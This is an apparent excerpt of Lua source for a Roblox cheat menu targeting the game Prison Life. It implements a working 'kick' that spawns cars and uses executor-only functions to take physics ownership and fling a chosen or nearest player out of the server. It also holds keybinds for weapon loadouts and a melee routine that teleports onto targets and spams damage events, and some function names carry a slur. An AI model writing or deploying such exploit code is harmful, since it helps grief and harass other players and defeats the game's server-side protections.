	CanvasSize = UDim2.new(0, 0, 0, 0),
	AutomaticCanvasSize = Enum.AutomaticSize.Y,
	ZIndex = 11,
}, plView)

local plLayout = make("UIListLayout", {
	SortOrder = Enum.SortOrder.LayoutOrder,
	Padding = UDim.new(0, 4),
}, plScroll)

local hrps = {}
local function get_hrps()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Character then
            local hrp = p.Character:FindFirstChild("HumanoidRootPart")
            if hrp then hrps[p] = hrp end
        end
        p.CharacterAdded:Connect(function(char)
            local hrp = char:WaitForChild("HumanoidRootPart", 10)
            if hrp then hrps[p] = hrp end
        end)
        p.CharacterRemoving:Connect(function()
            hrps[p] = nil
        end)
    end
end
task.spawn(get_hrps)

local LocalChar = player.Character
local LocalHumanoid = LocalChar and LocalChar:FindFirstChildOfClass("Humanoid")
player.CharacterAdded:Connect(function(char)
    LocalChar = char
    LocalHumanoid = char:WaitForChild("Humanoid", 30)
end)
player.CharacterRemoving:Connect(function()
    LocalChar = nil
    LocalHumanoid = nil
end)

local prison_life_teams = {
    Guards = Teams:FindFirstChild("Guards"),
    Inmates = Teams:FindFirstChild("Inmates"),
    Criminals = Teams:FindFirstChild("Criminals"),
    Neutral = Teams:FindFirstChild("Neutral")
}

local kick_attach_relatively
local kick_perform
local kick_start
local kick_stop
local kick_get_target

do
	local kickRunning = false
	local kickTargetPlayer = nil
	local kickTargetName = nil
	local kickToken = 0
	local kickThread = nil
	local kickAttemptThread = nil
	local kickPerformThread = nil
	local kickConns = {}
	local kickPerformConns = {}
	local kickSelfSitAllowed = false
	local kickGraceUntil = 0
	local kickLastTriggerAt = 0
	local kickOnStop = nil

	local function kick_clearConns()
		for _, c in ipairs(kickConns) do pcall(function() c:Disconnect() end) end
		table.clear(kickConns)
	end

	local function kick_clearPerformConns()
		for _, c in ipairs(kickPerformConns) do pcall(function() c:Disconnect() end) end
		table.clear(kickPerformConns)
	end

	local function kick_unsit(humanoid, useRemote)
		if not humanoid or not humanoid.Parent then return end
		pcall(function()
			local seatPart = humanoid.SeatPart
			if useRemote and replicatesignal and seatPart then
				local okSig, sig = pcall(function() return seatPart.RemoteDestroySeatWeld end)
				if okSig and sig then pcall(replicatesignal, sig) end
			end
			if useRemote and replicatesignal then
				local chair = workspace:FindFirstChild("woodchair")
				local woodSeat = chair and chair:FindFirstChild("Seat")
				if woodSeat and (seatPart == woodSeat or woodSeat.Occupant == humanoid) then
					local okWS, wSig = pcall(function() return woodSeat.RemoteDestroySeatWeld end)
					if okWS and wSig then pcall(replicatesignal, wSig) end
				end
			end
			local wasSeated = (seatPart ~= nil or humanoid.Sit)
			if humanoid.PlatformStand then
				humanoid.PlatformStand = false
			end
			humanoid.Sit = false
			if wasSeated then
				humanoid:ChangeState(Enum.HumanoidStateType.Jumping)
				humanoid.Jump = true
				task.defer(function()
					if humanoid and humanoid.Parent and not humanoid.SeatPart then
						pcall(function() humanoid.Jump = false end)
					end
				end)
			else
				humanoid.Jump = false
			end
		end)
	end

	local function kick_stop_session()
		local was = kickRunning
		local recentTrigger = (os.clock() - kickLastTriggerAt) < 1.5
		local stopCb = kickOnStop
		kickRunning = false
		kickSelfSitAllowed = false
		kickGraceUntil = 0
		kickTargetPlayer = nil
		kickTargetName = nil
		kickOnStop = nil
		kickToken += 1
		if kickPerformThread then pcall(task.cancel, kickPerformThread); kickPerformThread = nil end
		if kickAttemptThread then pcall(task.cancel, kickAttemptThread); kickAttemptThread = nil end
		if kickThread then pcall(task.cancel, kickThread); kickThread = nil end
		kick_clearPerformConns()
		kick_clearConns()
		if was then
			if type(setsimulationradius) == "function" then
				pcall(setsimulationradius, 1000)
			elseif type(sethiddenproperty) == "function" then
				pcall(sethiddenproperty, player, "SimulationRadius", 1000)
				pcall(sethiddenproperty, player, "MaximumSimulationRadius", 1000)
			end
		end
		local character = player.Character
		local humanoid = character and character:FindFirstChildOfClass("Humanoid")
		local hrp = character and character:FindFirstChild("HumanoidRootPart")
		if hrp and was then
			pcall(function()
				hrp.AssemblyLinearVelocity = Vector3.zero
				hrp.AssemblyAngularVelocity = Vector3.zero
			end)
		end
		if humanoid and (was or humanoid.Sit or humanoid.SeatPart) then
			kick_unsit(humanoid, true)
		end
		if was and recentTrigger then
			-- Catch delayed RemoteCreateSeatWeld packets arriving slightly after stop so we never stay stuck in woodchair.
			task.spawn(function()
				local deadline = os.clock() + 1.2
				while not kickRunning and os.clock() < deadline do
					local sc = player.Character
					local sh = sc and sc:FindFirstChildOfClass("Humanoid")
					if sh and (sh.Sit or sh.SeatPart) then
						kick_unsit(sh, true)
					end
					task.wait(0.1)
				end
			end)
		end
		if was and stopCb then
			pcall(stopCb, false)
		end
		return was
	end

	kick_stop = function()
		if kick_stop_session() then
			if addConsoleLog then pcall(addConsoleLog, "Kick stopped") end
		end
	end

	kick_get_target = function()
		return kickRunning and kickTargetPlayer or nil
	end

	kick_attach_relatively = function(flinger, to_fling, angular_vel, linear_vel, handle, offset)
		local og_angular = flinger.AssemblyAngularVelocity
		local og_linear = flinger.AssemblyLinearVelocity

		flinger.AssemblyLinearVelocity = linear_vel
		flinger.AssemblyAngularVelocity = angular_vel
		local to_fling_cf = to_fling.CFrame
		flinger.CFrame = CFrame.new(to_fling_cf.X, to_fling_cf.Y, to_fling_cf.Z) * offset
		RunService.Heartbeat:Wait()
		if not flinger.Parent or not to_fling.Parent then return false end
		if handle and type(sethiddenproperty) == "function" then
			pcall(sethiddenproperty, flinger, "PhysicsRepRootRef", handle)
		end

		flinger.AssemblyLinearVelocity = linear_vel
		flinger.AssemblyAngularVelocity = angular_vel
		flinger.CFrame = to_fling.CFrame * offset
		to_fling.AssemblyAngularVelocity = Vector3.zero
		to_fling.AssemblyLinearVelocity = Vector3.zero
		RunService.RenderStepped:Wait()
		flinger.AssemblyAngularVelocity = og_angular
		flinger.AssemblyLinearVelocity = og_linear
		if not flinger.Parent or not to_fling.Parent then return false end
		return true
	end

	local function kick_trigger(humanoid)
		local anim = Instance.new("Animation")
		anim.AnimationId = "rbxassetid://72042024"
		local animator = humanoid:FindFirstChildOfClass("Animator")
		if not animator then return end
		if replicatesignal then
			local chair = workspace:FindFirstChild("woodchair")
			local seat = chair and chair:FindFirstChild("Seat")
			if seat then
				kickLastTriggerAt = os.clock()
				pcall(replicatesignal, seat.RemoteCreateSeatWeld, humanoid)
			end
		end
		local loaded = animator:LoadAnimation(anim)
		anim:Destroy()
		loaded:Play()
		loaded:Stop(0)
		pcall(function() loaded:Destroy() end)
		return true
	end

	local function kick_on_sat(target_humanoid)
		local self_humanoid = player.Character
			and player.Character:FindFirstChildOfClass("Humanoid")
		if not self_humanoid then return end
		local seat = target_humanoid.SeatPart
		if not seat then return end
		if seat:IsA("VehicleSeat") then
			local seat_car = seat.Parent and seat.Parent.Parent
			local vehicles = workspace:FindFirstChild("CarContainer")
			if not seat_car or seat_car.Parent ~= vehicles then return end
			local function handle_dumb_seat(s)
				if s.Occupant then return false end
				kickSelfSitAllowed = true
				kickGraceUntil = os.clock() + 0.45
				s:Sit(self_humanoid)
				kick_trigger(self_humanoid)
				kickSelfSitAllowed = false
				task.delay(0.45, function()
					if self_humanoid and self_humanoid.Parent and (self_humanoid.Sit or self_humanoid.SeatPart ~= nil) then
						kick_unsit(self_humanoid, false)
						task.wait(0.18)
						if self_humanoid and self_humanoid.Parent and (self_humanoid.Sit or self_humanoid.SeatPart ~= nil) then
							kick_unsit(self_humanoid, true)
						end
					end
				end)
				return true
			end
			for _, thing in seat_car:QueryDescendants("Seat") do
				if handle_dumb_seat(thing) then break end
			end
			for _, thing in seat_car:QueryDescendants("VehicleSeat") do
				if handle_dumb_seat(thing) then break end
			end
		end
	end

	kick_perform = function(angular_vel, linear_vel, offset, victim, is_lagger, is_active_fn)
		if not victim and not is_lagger then return end
		local cars_folder = workspace:FindFirstChild("CarContainer")
		if not cars_folder then return end

		local self_char = player.Character
		if not self_char then return end
		local self_hum = self_char:FindFirstChildOfClass("Humanoid")
		local self_hrp = self_char:FindFirstChild("HumanoidRootPart")
		if not self_hrp then return end
		if self_hum and (self_hum.Sit or self_hum.SeatPart) then
			kick_unsit(self_hum, true)
			task.wait(0.15)
		end

		local events = ReplicatedStorage:WaitForChild("Remotes")
		local interact_event = events:WaitForChild("InteractWithItem")
		local buttons_container = workspace:WaitForChild("Prison_ITEMS"):WaitForChild("buttons")

		local car_spawns = {}
		local unspawnable_button_color = Color3.fromRGB(33, 84, 185)
		for _, button in buttons_container:GetChildren() do
			if button.Name == "Car Spawner" then
				local true_button = button:FindFirstChild("Car Spawner")
				if true_button then
					car_spawns[true_button] = true_button.Position
				end
			end
		end

		local closest_button, closest_button_pos = nil, self_hrp.Position
		local closest_distance = math.huge
		for button_part, button_position in car_spawns do
			if button_part.Color == unspawnable_button_color then continue end
			local distance = (self_hrp.Position - button_position).Magnitude
			if distance < closest_distance then
				closest_distance = distance
				closest_button = button_part
				closest_button_pos = button_position
			end
		end

		if not closest_button then
			task.wait(0.5)
			return
		end

		-- Prison Life cars in CarContainer have model pivots near Y = -504 while spawner pads
		-- and VehicleSeats sit around Y = +52..+96, so match new cars by 2D XZ distance (or VehicleSeat).
		local function isNearSpawnXZ(pos)
			local dx = pos.X - closest_button_pos.X
			local dz = pos.Z - closest_button_pos.Z
			return (dx * dx + dz * dz) < (140 * 140)
		end

		local car_to_use = nil
		local car_added_con
		car_added_con = cars_folder.ChildAdded:Connect(function(new_car)
			if car_to_use or not new_car:IsA("Model") then return end
			if isNearSpawnXZ(new_car:GetPivot().Position) then
				car_to_use = new_car
				pcall(function() car_added_con:Disconnect() end)
				return
			end
			task.spawn(function()
				local body = new_car:WaitForChild("Body", 1.5)
				local vs = body and body:FindFirstChild("VehicleSeat")
				if not car_to_use and vs and isNearSpawnXZ(vs.Position) then
					car_to_use = new_car
					pcall(function() car_added_con:Disconnect() end)
				end
			end)
		end)
		table.insert(kickPerformConns, car_added_con)

		task.delay(10, function()
			if car_added_con then pcall(function() car_added_con:Disconnect() end) end
		end)

		local timeout = 10
		local began = os.clock()
		repeat
			if (victim and victim.Parent ~= Players) or (is_active_fn and not is_active_fn()) then
				kick_clearPerformConns()
				return
			end
			if not self_hum or not self_hum.Parent or self_hum.Health <= 0 or not self_hrp.Parent then
				kick_clearPerformConns()
				return
			end
			if not kickSelfSitAllowed and os.clock() >= kickGraceUntil and (self_hum.Sit or self_hum.SeatPart) then
				kick_unsit(self_hum, false)
			end
			if closest_button.Color == unspawnable_button_color then
				local nextBtn, nextPos, nextDist = nil, nil, math.huge
				for button_part, button_position in car_spawns do
					if button_part.Color ~= unspawnable_button_color then
						local d = (self_hrp.Position - button_position).Magnitude
						if d < nextDist then
							nextDist = d
							nextBtn = button_part
							nextPos = button_position
						end
					end
				end
				if nextBtn then
					closest_button = nextBtn
					closest_button_pos = nextPos
				else
					task.wait(0.25)
				end
			end
			local needRepWait = (self_hrp.Position - closest_button_pos).Magnitude > 25
			self_hrp.AssemblyLinearVelocity = Vector3.zero
			self_hrp.CFrame = CFrame.new(closest_button_pos + Vector3.new(0, 3, 0))
			if needRepWait then
				-- Wait briefly after long-distance warp so the server accepts InteractWithItem distance check.
				task.wait(0.18)
				if (victim and victim.Parent ~= Players) or (is_active_fn and not is_active_fn()) then
					kick_clearPerformConns()
					return
				end
			end
			pcall(interact_event.InvokeServer, interact_event, closest_button)
			if (victim and victim.Parent ~= Players) or (is_active_fn and not is_active_fn()) then
				kick_clearPerformConns()
				return
			end
			if not car_to_use then
				task.wait(0.12)
			end
			if not self_hrp.Parent then
				kick_clearPerformConns()
				return
			end
		until os.clock() - began > timeout or car_to_use

		if car_added_con then pcall(function() car_added_con:Disconnect() end) end
		if not car_to_use then
			kick_clearPerformConns()
			return
		end

		local body = car_to_use:WaitForChild("Body", 2)
		if not body then
			kick_clearPerformConns()
			return
		end
		local seat = body:WaitForChild("VehicleSeat", 2)
		if not seat then
			kick_clearPerformConns()
			return
		end

		local span = 5
		offset = offset or CFrame.identity
		local initial_began = os.clock()
		local wheels = car_to_use:WaitForChild("Wheels", span)

		local target_limb_to_tp = nil
		local instance_handle = nil
		local has_sethiddenproperty = type(sethiddenproperty) == "function"
		local has_setsimulationradius = type(setsimulationradius) == "function"
		local has_handle = InstanceHandle ~= nil

		local char_added_con
		local target_char = victim and victim.Character
		if victim then
			char_added_con = victim.CharacterAdded:Connect(function(char)
				local target_limb = char:WaitForChild("HumanoidRootPart", 30)
				if target_limb then
					target_limb_to_tp = target_limb
					if has_sethiddenproperty and has_handle then
						local okH, h = pcall(InstanceHandle.new, target_limb)
						if okH then instance_handle = h end
					end
				end
			end)
			table.insert(kickPerformConns, char_added_con)
			if target_char then
				task.spawn(function()
					local target_limb = target_char:WaitForChild("HumanoidRootPart", 30)
					if target_limb then
						target_limb_to_tp = target_limb
						if has_sethiddenproperty and has_handle then
							local okH, h = pcall(InstanceHandle.new, target_limb)
							if okH then instance_handle = h end
						end
					end
				end)
			end
		end

		xpcall(function()
			if is_lagger and self_char:FindFirstChildOfClass("Humanoid") then
				span = .5
				local stupid = CFrame.new(-100, 56, 2411)
				replicatesignal(seat.RemoteCreateSeatWeld, self_char:FindFirstChildOfClass("Humanoid"))
				local zero = Vector3.zero
				while os.clock() - began < span and car_to_use.Parent and self_hrp and self_hrp.Parent do
					seat.CFrame = stupid
					seat.AssemblyAngularVelocity = zero
					seat.AssemblyLinearVelocity = zero
					self_hrp.AssemblyAngularVelocity = zero
					self_hrp.AssemblyLinearVelocity = zero
					if wheels then
						for _, wheel in wheels:QueryDescendants("BasePart") do
							wheel.CFrame = stupid
							wheel.AssemblyAngularVelocity = zero
							wheel.AssemblyLinearVelocity = zero
						end
					end
					RunService.Heartbeat:Wait()
				end
				replicatesignal(seat.RemoteDestroySeatWeld)
			elseif victim then
				while os.clock() - initial_began < span and seat.Parent and victim.Parent == Players do
					if is_active_fn and not is_active_fn() then break end
					if not self_hum or not self_hum.Parent or self_hum.Health <= 0 or not self_hrp.Parent then break end
					if not kickSelfSitAllowed and os.clock() >= kickGraceUntil and (self_hum.Sit or self_hum.SeatPart) then
						kick_unsit(self_hum, false)
					end
					if not target_limb_to_tp or not target_limb_to_tp.Parent then
						RunService.Heartbeat:Wait()
						continue
					end
					local target_hum = target_limb_to_tp.Parent:FindFirstChildOfClass("Humanoid")
					if target_hum and target_hum.Health <= 0 then
						break
					end
					if has_setsimulationradius then
						setsimulationradius(699999999999999999)
					elseif has_sethiddenproperty then
						sethiddenproperty(player, "MaximumSimulationRadius", 69420000000000000)
						sethiddenproperty(player, "SimulationRadius", 69420000000000000)
					end
					if not kick_attach_relatively(seat, target_limb_to_tp, angular_vel, linear_vel, instance_handle, offset) then break end
					if wheels then
						for _, thing in wheels:QueryDescendants("BasePart") do
							thing.CFrame = seat.CFrame
						end
					end
				end
			end
		end, function(err)
			print("Kick error:", err)
		end)
		if char_added_con then pcall(function() char_added_con:Disconnect() end) end
		kick_clearPerformConns()
		if has_setsimulationradius then
			pcall(setsimulationradius, 1000)
		elseif has_sethiddenproperty then
			pcall(sethiddenproperty, player, "MaximumSimulationRadius", 1000)
			pcall(sethiddenproperty, player, "SimulationRadius", 1000)
		end
	end

	local function kick_attach_target_seat_watchers(targetPlayer, token)
		local function handle_char(char)
			if not kickRunning or token ~= kickToken then return end
			local humanoid = char:WaitForChild("Humanoid", 50)
			if not humanoid or not kickRunning or token ~= kickToken then return end
			table.insert(kickConns, humanoid:GetPropertyChangedSignal("SeatPart"):Connect(function()
				if kickRunning and token == kickToken and humanoid.SeatPart then
					kick_on_sat(humanoid)
				end
			end))
			if humanoid.SeatPart then kick_on_sat(humanoid) end
		end
		if targetPlayer.Character then task.spawn(handle_char, targetPlayer.Character) end
		table.insert(kickConns, targetPlayer.CharacterAdded:Connect(handle_char))
	end

	local function kick_attach_self_seat_guard(token)
		local function bind_char(char)
			if not kickRunning or token ~= kickToken or not char then return end
			local humanoid = char:WaitForChild("Humanoid", 30)
			if not humanoid or not kickRunning or token ~= kickToken then return end
			local recovering = false
			local function check_jump(forceJump)
				if not kickRunning or token ~= kickToken or kickSelfSitAllowed then return end
				if not (forceJump or humanoid.Sit or humanoid.SeatPart ~= nil) then return end
				if recovering then return end
				recovering = true
				task.spawn(function()
					-- Respect the 0.45s seat-kick trigger window so we don't cancel our own kick before it hits the target.
					local waitLeft = kickGraceUntil - os.clock()
					if waitLeft > 0 then
						task.wait(waitLeft)
					end
					for attempt = 1, 18 do
						if not kickRunning or token ~= kickToken or not humanoid.Parent then break end
						if kickSelfSitAllowed or os.clock() < kickGraceUntil then break end
						if not humanoid.Sit and humanoid.SeatPart == nil then break end
						kick_unsit(humanoid, attempt >= 10)
						RunService.Heartbeat:Wait()
					end
					recovering = false
				end)
			end
			table.insert(kickConns, humanoid.Seated:Connect(function(active)
				if active then check_jump(true) end
			end))
			table.insert(kickConns, humanoid:GetPropertyChangedSignal("Sit"):Connect(function()
				if humanoid.Sit then check_jump(false) end
			end))
			table.insert(kickConns, humanoid:GetPropertyChangedSignal("SeatPart"):Connect(function()
				if humanoid.SeatPart ~= nil then check_jump(true) end
			end))
			if humanoid.Sit or humanoid.SeatPart ~= nil then
				check_jump(true)
			end
		end
		if player.Character then task.spawn(bind_char, player.Character) end
		table.insert(kickConns, player.CharacterAdded:Connect(bind_char))
	end

	local function kick_seat_step(targetPlayer, isActiveFn)
		local self_char = player.Character
		local humanoid = self_char and self_char:FindFirstChildOfClass("Humanoid")
		local hrp = targetPlayer.Character and targetPlayer.Character:FindFirstChild("HumanoidRootPart")
		local cars_folder = workspace:FindFirstChild("CarContainer")

		if humanoid and (humanoid.SeatPart or humanoid.Sit) then
			if not kickSelfSitAllowed and os.clock() >= kickGraceUntil then
				kick_unsit(humanoid, true)
				task.wait(0.1)
			else
				task.wait(0.15)
				return
			end
		end

		if not humanoid or not hrp or humanoid.SeatPart or humanoid.Health <= 0 then
			task.wait(0.25)
			return
		end

		if not cars_folder then task.wait(0.5); return end

		local target_poss = { hrp.Position }
		for _, car in cars_folder:GetChildren() do
			if isActiveFn and not isActiveFn() then return end
			local seat = car:FindFirstChildOfClass("VehicleSeat")
			if not seat or (type(isnetworkowner) == "function" and isnetworkowner(seat)) then continue end

			if targetPlayer.Team and targetPlayer.Team.Name == "Neutral" then
				seat.CFrame = seat.CFrame * CFrame.new(0, -2, 5)
			end

			local seat_pos = seat.Position
			for _, pos in target_poss do
				if (seat_pos - pos).Magnitude < 30 then
					task.wait(0.3)
					if isActiveFn and not isActiveFn() then return end
					for _, _normal_seat in car:QueryDescendants("Seat") do
						if not seat.Occupant then
							kickSelfSitAllowed = true
							kickGraceUntil = os.clock() + 0.45
							seat:Sit(humanoid)
							kick_trigger(humanoid)
							kickSelfSitAllowed = false
							task.delay(0.45, function()
								if humanoid and humanoid.Parent and (humanoid.Sit or humanoid.SeatPart ~= nil) then
									kick_unsit(humanoid, false)
									task.wait(0.18)
									if humanoid and humanoid.Parent and (humanoid.Sit or humanoid.SeatPart ~= nil) then
										kick_unsit(humanoid, true)
									end
								end
							end)
							break
						end
					end
				end
			end
		end
	end

	kick_start = function(targetPlayer, onStop)
		if not targetPlayer or targetPlayer.Parent ~= Players then return false end
		if targetPlayer == player then
			if addConsoleLog then pcall(addConsoleLog, "Kick blocked: cannot kick yourself", true) end
			return false
		end

		kick_stop_session()

		kickRunning = true
		kickTargetPlayer = targetPlayer
		kickTargetName = targetPlayer.Name
		kickOnStop = onStop
		local token = kickToken
		if addConsoleLog then pcall(addConsoleLog, "Attempting kick on " .. targetPlayer.Name) end

		local function finishKick()
			if not kickRunning or token ~= kickToken then return end
			local wasLeft = targetPlayer.Parent ~= Players
			local stopCb = kickOnStop
			kickRunning = false
			kickSelfSitAllowed = false
			kickTargetPlayer = nil
			kickTargetName = nil
			kickOnStop = nil
			kickToken += 1
			if kickPerformThread then pcall(task.cancel, kickPerformThread); kickPerformThread = nil end
			if kickAttemptThread then pcall(task.cancel, kickAttemptThread); kickAttemptThread = nil end
			if kickThread then pcall(task.cancel, kickThread); kickThread = nil end
			kick_clearPerformConns()
			kick_clearConns()
			if type(setsimulationradius) == "function" then
				pcall(setsimulationradius, 1000)
			elseif type(sethiddenproperty) == "function" then
				pcall(sethiddenproperty, player, "SimulationRadius", 1000)
				pcall(sethiddenproperty, player, "MaximumSimulationRadius", 1000)
			end
			local recentTrigger = (os.clock() - kickLastTriggerAt) < 1.5
			local sc = player.Character
			local sh = sc and sc:FindFirstChildOfClass("Humanoid")
			local shrp = sc and sc:FindFirstChild("HumanoidRootPart")
			if shrp then
				pcall(function()
					shrp.AssemblyLinearVelocity = Vector3.zero
					shrp.AssemblyAngularVelocity = Vector3.zero
				end)
			end
			if sh and (sh.Sit or sh.SeatPart) then
				kick_unsit(sh, true)
			end
			if recentTrigger then
				task.spawn(function()
					local deadline = os.clock() + 1.2
					while not kickRunning and os.clock() < deadline do
						local curChar = player.Character
						local curHum = curChar and curChar:FindFirstChildOfClass("Humanoid")
						if curHum and (curHum.Sit or curHum.SeatPart) then
							kick_unsit(curHum, true)
						end
						task.wait(0.1)
					end
				end)
			end
			if addConsoleLog and not wasLeft then
				pcall(addConsoleLog, "Kick stopped")
			end
			if stopCb then
				pcall(stopCb, wasLeft)
			end
		end

		kick_attach_self_seat_guard(token)
		kick_attach_target_seat_watchers(targetPlayer, token)
		table.insert(kickConns, Players.PlayerRemoving:Connect(function(leaving)
			if leaving == targetPlayer and kickRunning and token == kickToken then
				task.defer(finishKick)
			end
		end))

		kickThread = task.spawn(function()
			while kickRunning and token == kickToken and targetPlayer.Parent == Players do
				kick_seat_step(targetPlayer, function()
					return kickRunning and token == kickToken and targetPlayer.Parent == Players
				end)
				RunService.RenderStepped:Wait()
			end
			if token == kickToken and kickRunning then
				finishKick()
			end
		end)

		kickAttemptThread = task.spawn(function()
			local performBusy = false
			local lastPerformEnd = 0
			while kickRunning and token == kickToken and targetPlayer.Parent == Players do
				local selfChar = player.Character
				local selfHum = selfChar and selfChar:FindFirstChildOfClass("Humanoid")
				local selfHrp = selfChar and selfChar:FindFirstChild("HumanoidRootPart")
				if selfHum and not kickSelfSitAllowed and os.clock() >= kickGraceUntil and (selfHum.Sit or selfHum.SeatPart) then
					kick_unsit(selfHum, true)
				end
				local char = targetPlayer.Character
				local hrp = char and char:FindFirstChild("HumanoidRootPart")
				local hum = char and char:FindFirstChildOfClass("Humanoid")
				if selfHrp and selfHum and selfHum.Health > 0
					and hrp and hum and hum.Health > 0
					and not performBusy and (os.clock() - lastPerformEnd) >= 0.35 then
					performBusy = true
					kickPerformThread = task.spawn(function()
						local ok, err = pcall(kick_perform, Vector3.zero, Vector3.zero, nil, targetPlayer, nil, function()
							return kickRunning and token == kickToken and targetPlayer.Parent == Players
						end)
						if not ok and addConsoleLog then
							pcall(addConsoleLog, "Kick failed: " .. tostring(err), true)
						end
						kickPerformThread = nil
						local sc = player.Character
						local sh = sc and sc:FindFirstChildOfClass("Humanoid")
						if sh and os.clock() >= kickGraceUntil and (sh.Sit or sh.SeatPart) then
							kick_unsit(sh, true)
						end
						lastPerformEnd = os.clock()
						performBusy = false
					end)
				end
				task.wait(0.15)
			end
			if token == kickToken and kickRunning and targetPlayer.Parent ~= Players then
				finishKick()
			end
		end)
		return true
	end
end

gui.Destroying:Connect(kick_stop)

do
    local bindings = {}
    local buttons = {}
    local capturing

    make("TextLabel", {
        Name = "Title",
        Position = UDim2.fromOffset(12, 8),
        Size = UDim2.new(1, -24, 0, 20),
        BackgroundTransparency = 1,
        Text = "KEYBINDS",
        Font = Enum.Font.Ubuntu,
        TextSize = 14,
        TextColor3 = C.accent,
        TextXAlignment = Enum.TextXAlignment.Left,
        ZIndex = 11,
    }, keybinds.view)
    make("Frame", {
        Position = UDim2.fromOffset(12, 30),
        Size = UDim2.new(1, -24, 0, 1),
        BackgroundColor3 = C.outline,
        BackgroundTransparency = 0.6,
        BorderSizePixel = 0,
        ZIndex = 11,
    }, keybinds.view)
    local list = make("ScrollingFrame", {
        Position = UDim2.fromOffset(12, 36),
        Size = UDim2.new(1, -24, 1, -42),
        BackgroundTransparency = 1,
        BorderSizePixel = 0,
        ScrollBarThickness = 3,
        ScrollBarImageColor3 = C.scrollThumb,
        CanvasSize = UDim2.new(0, 0, 0, 0),
        AutomaticCanvasSize = Enum.AutomaticSize.Y,
        ZIndex = 11,
    }, keybinds.view)
    make("UIListLayout", {
        SortOrder = Enum.SortOrder.LayoutOrder,
        Padding = UDim.new(0, 4),
    }, list)

    local function report(message)
        pcall(function()
            StarterGui:SetCore("SendNotification", {Title = "Keybinds", Text = message, Duration = 4})
        end)
    end

    local function nearestPlayer()
        local character = player.Character
        local root = character and character:FindFirstChild("HumanoidRootPart")
        if not root then return nil end
        local nearest, nearestDistance = nil, math.huge
        for _, other in ipairs(Players:GetPlayers()) do
            if other ~= player then
                local otherCharacter = other.Character
                local otherRoot = otherCharacter and otherCharacter:FindFirstChild("HumanoidRootPart")
                local humanoid = otherCharacter and otherCharacter:FindFirstChildOfClass("Humanoid")
                if otherRoot and humanoid and humanoid.Health > 0 then
                    local distance = (root.Position - otherRoot.Position).Magnitude
                    if distance < nearestDistance then
                        nearest, nearestDistance = other, distance
                    end
                end
            end
        end
        return nearest
    end

    local function runLoadout(name)
        local success, message = getguns(name)
        if not success then report(tostring(message)) end
    end

    local actions = {
        {id = "antiKick", label = "Anti Kick", run = function() bypassToggle:set(not bypassToggle.value) end},
        {id = "kick", label = "Kick Nearest", run = function()
            local target = nearestPlayer()
            if target then kick_start(target) else report("No nearby player found") end
        end},
        {id = "lx2", label = "Loadout MP5 Rem", run = function() runLoadout("lx2") end},
        {id = "lx3", label = "Loadout AK Rem", run = function() runLoadout("lx3") end},
        {id = "lx1", label = "GP M4 Rem", run = function() runLoadout("lx1") end},
        {id = "lx4", label = "GP FAL Rem", run = function() runLoadout("lx4") end},
        {id = "lx5", label = "GP FAL M4", run = function() runLoadout("lx5") end},
    }

    local function refreshButtons()
        for id, button in pairs(buttons) do
            button.Text = capturing == id and "Press key" or (bindings[id] and bindings[id].Name or "Unset")
        end
    end

    for order, action in ipairs(actions) do
        local row = make("Frame", {
            Size = UDim2.new(1, 0, 0, 30),
            BackgroundColor3 = C.tab,
            BackgroundTransparency = 0.5,
            BorderSizePixel = 0,
            LayoutOrder = order,
            ZIndex = 12,
        }, list)
        squareCorners(row)
        outline(row)
        make("TextLabel", {
            Position = UDim2.fromOffset(8, 0),
            Size = UDim2.new(1, -120, 1, 0),
            BackgroundTransparency = 1,
            Text = action.label,
            Font = Enum.Font.Ubuntu,
            TextSize = 11,
            TextColor3 = C.text,
            TextXAlignment = Enum.TextXAlignment.Left,
            TextTruncate = Enum.TextTruncate.AtEnd,
            ZIndex = 13,
        }, row)
        local keyButton = make("TextButton", {
            AnchorPoint = Vector2.new(1, 0.5),
            Position = UDim2.new(1, -6, 0.5, 0),
            Size = UDim2.fromOffset(96, 22),
            BackgroundColor3 = C.editor,
            BackgroundTransparency = 0.2,
            BorderSizePixel = 0,
            Text = "Unset",
            Font = Enum.Font.Ubuntu,
            TextSize = 11,
            TextColor3 = C.accent,
            TextTruncate = Enum.TextTruncate.AtEnd,
            ZIndex = 13,
        }, row)
        squareCorners(keyButton)
        outline(keyButton)
        buttons[action.id] = keyButton
        keyButton.Activated:Connect(function()
            capturing = action.id
            refreshButtons()
        end)
    end

    local inputConnection = UserInputService.InputBegan:Connect(function(input, processed)
        if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
        if UserInputService:GetFocusedTextBox() then return end
        local key = input.KeyCode
        if capturing then
            if key == Enum.KeyCode.Unknown then return end
            if key == Enum.KeyCode.Delete then
                bindings[capturing] = nil
            elseif key ~= Enum.KeyCode.Escape then
                for id, assigned in pairs(bindings) do
                    if assigned == key then bindings[id] = nil end
                end
                bindings[capturing] = key
            end
            capturing = nil
            refreshButtons()
            return
        end
        if processed then return end
        for _, action in ipairs(actions) do
            if bindings[action.id] == key then
                task.spawn(action.run)
                break
            end
        end
    end)
    keybinds.view:GetPropertyChangedSignal("Visible"):Connect(function()
        if not keybinds.view.Visible then
            capturing = nil
            refreshButtons()
        end
    end)
    window:GetPropertyChangedSignal("Visible"):Connect(function()
        if not window.Visible then
            capturing = nil
            refreshButtons()
        end
    end)
    gui.Destroying:Connect(function() inputConnection:Disconnect() end)
end

local function punch_retard(retard, part, self_hrp, target_hum, target_char)
    local began = os.clock()
    local zer_vel = Vector3.zero
    local handle = InstanceHandle.new(part)
    local offset = CFrame.new(0, -6, 0) * CFrame.Angles(90, 0, 90)
    local prev_hp = target_hum.Health
    local shanked = false
    local og_char = LocalChar
    local damage_took_con = target_hum.HealthChanged:Connect(function(health)
        if (prev_hp - health) >= 20 then
            shanked = true
        end
    end)
    local span = 1
    local success, err = pcall(function()
        while not shanked and not target_char:FindFirstChildOfClass("ForceField") and (os.clock() - began) < span and LocalHumanoid and LocalHumanoid.Health > 0 and target_hum.Health > 0 and LocalChar == og_char and part.Parent do
            kick_attach_relatively(self_hrp, part, zer_vel, zer_vel, handle, offset)
            local melee_event = ReplicatedStorage:WaitForChild("meleeEvent")
            melee_event:FireServer(retard, 1, 1)
            melee_event:FireServer(retard, 1, 1)
        end
    end)
    damage_took_con:Disconnect()
end

local function get_optimized_position(self_hrp, target_hrp, target_char)
    local self_hrp_pos = self_hrp.Position
    local target_hrp_pos = target_hrp.Position
    local offsets = {
        {  0,  1,  0 }, {  0, -1,  0 }, { -1,  0,  0 }, {  1,  0,  0 },
        { -1,  1,  0 }, {  1,  1,  0 }, { -1, -1,  0 }, {  1, -1,  0 },
